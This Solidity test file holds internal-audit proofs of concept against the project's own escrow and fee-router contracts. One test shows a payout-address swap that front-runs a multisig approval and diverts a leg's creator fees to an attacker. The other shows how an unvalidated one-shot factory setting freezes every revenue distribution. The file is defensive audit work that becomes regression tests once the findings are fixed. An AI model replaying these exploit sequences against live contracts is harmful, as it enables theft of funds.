// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {ArgusV6Escrow} from "../../src/ArgusV6Escrow.sol";
import {ArgusV6FeeRouter} from "../../src/ArgusV6FeeRouter.sol";
import {IArgusV6FeeRouter} from "../../src/interfaces/IArgusV6FeeRouter.sol";
import {RouterLeg} from "../../src/types/ArgusV6Types.sol";
import {FullLineUnitBase} from "../fullline/FullLineUnitBase.sol";

/// @notice IA-2 (internal audit, money path) proofs of concept. Each test PASSES while the finding it names exists
///         (IA_SCOPE §9.2): it asserts the bad behaviour, so the fix turns it red and remediation flips it into a
///         regression test. Fixture: the full line in the unit environment (`FullLineUnitBase`, R14): every contract
///         is real except the lock vault (R-LV-1) and the unit environment's price venue (no Uniswap v3 on a unit EVM).
///         Findings: docs/portal9/audit/IA2_FINDINGS.md.
contract IA2FindingsTest is FullLineUnitBase {
    address constant NEW_WALLET = address(0x0E3A11E7);
    address constant ATTACKER = address(0xBADBAD);

    /// @notice IA2-001: `approvePayoutRequest(token, leg)` does not name the address it approves. Between the moment
    ///         the Safe's owners review the pending request and the moment their transaction executes (hours on a
    ///         multisig, R17c Q1), the leg's key can `cancelPayoutRequest` and re-request a different address; the
    ///         Safe's transaction then moves the leg, its undrawn balance and (here) nothing else to the swapped
    ///         address. With a compromised payee key (§15.10's case, the reason a change is requested at all) the
    ///         attacker keeps the stream through the very approval meant to end it.
    function test_IA2_001_approvePayoutRequestAppliesASwappedAddress() public {
        address token = _launchOne(USDC, _wallet(W));
        ArgusV6Escrow esc = _escrow(token);
        _next(10); // past the snipe window
        _tradeRounds(token, 2, 1_000e6);
        uint256 owed;
        (,, owed) = esc.legOwed(0, 0);
        assertGt(owed, 0, "the WALLET leg has undrawn creator fees");

        // The owner of W asks the Safe to move leg 0 to its fresh wallet. This is what the Safe's owners review and sign.
        vm.prank(W);
        registry.requestPayoutChange(token, 0, NEW_WALLET);
        (address reviewed,) = registry.pendingRequest(token, 0);
        assertEq(reviewed, NEW_WALLET, "the request the Safe reviewed");

        // Before the Safe's transaction lands, whoever holds W's key swaps the request. No waiting period, no check.
        vm.startPrank(W);
        registry.cancelPayoutRequest(token, 0);
        registry.requestPayoutChange(token, 0, ATTACKER);
        vm.stopPrank();

        // The Safe's signed call carries only (token, leg): it applies whatever is pending at execution.
        vm.prank(SAFE);
        registry.approvePayoutRequest(token, 0);
        assertEq(registry.configOf(token).wallet, ATTACKER, "the leg moved to an address the Safe never reviewed");
        assertTrue(registry.configOf(token).wallet != reviewed);

        // The leg's undrawn balance followed it (R-ESC-5), and so does every future fee: a keeper's claim pays ATTACKER.
        uint256 b0 = IERC20(USDC).balanceOf(ATTACKER);
        vm.prank(KEEPER);
        uint256 paid = esc.claimCreator();
        assertEq(paid, owed, "the whole undrawn balance");
        assertEq(IERC20(USDC).balanceOf(ATTACKER) - b0, owed, "paid to the swapped address");
        assertEq(IERC20(USDC).balanceOf(NEW_WALLET), 0, "the reviewed wallet got nothing");
    }

    /// @notice IA2-002: `FeeRouter.setBasketFactory` is one-shot and unvalidated, and `distribute` calls
    ///         `isBasket(token)` on it unguarded for EVERY token. A value that does not answer `isBasket` (no code yet: a
    ///         mispredicted or not-yet-deployed CREATE2 address; or any contract without the function) makes every
    ///         `distribute` revert, forever: there is no second `setBasketFactory` and no other path out of the router.
    ///         All platform revenue (every quote's treasury share, CTO fees, forwarded Portal 1-8 funds) is frozen.
    ///         A fresh router is used because the fixture's router is already wired to the real factory.
    function test_IA2_002_unansweringBasketFactoryFreezesEveryDistribute() public {
        ArgusV6FeeRouter r2 = new ArgusV6FeeRouter(SAFE, pm, BUYBACK, TEAM);
        address noCode = address(0xBA5CE7FAC70); // e.g. the factory's predicted address before (or without) its deploy
        assertEq(noCode.code.length, 0);
        vm.prank(SAFE);
        r2.setBasketFactory(noCode); // accepted: only `!= 0` is checked
        _give(USDC, address(r2), 1_000e6); // revenue arrives (6909 redeemed, CTO fee, forwarded funds: all the same)

        vm.expectRevert(); // `isBasket` on an address with no code: empty return data, ABI decode fails
        r2.distribute(USDC);
        vm.expectRevert();
        r2.distribute(Q18);

        // Not repairable: the setter is one-shot, and nothing else moves unallocated funds.
        vm.prank(SAFE);
        vm.expectRevert(IArgusV6FeeRouter.BasketFactoryAlreadySet.selector);
        r2.setBasketFactory(basketFactory);
        assertEq(r2.pending(RouterLeg.BUYBACK, USDC) + r2.pending(RouterLeg.TEAM, USDC), 0, "nothing ever allocated");
        assertEq(IERC20(USDC).balanceOf(address(r2)), 1_000e6, "frozen in the router");

        // The same with a contract that has code but no `isBasket` (e.g. the wrong one of two predicted addresses).
        ArgusV6FeeRouter r3 = new ArgusV6FeeRouter(SAFE, pm, BUYBACK, TEAM);
        vm.prank(SAFE);
        r3.setBasketFactory(address(reg)); // the QuoteRegistry: code, no `isBasket`
        _give(USDC, address(r3), 1e6);
        vm.expectRevert();
        r3.distribute(USDC);
    }
}
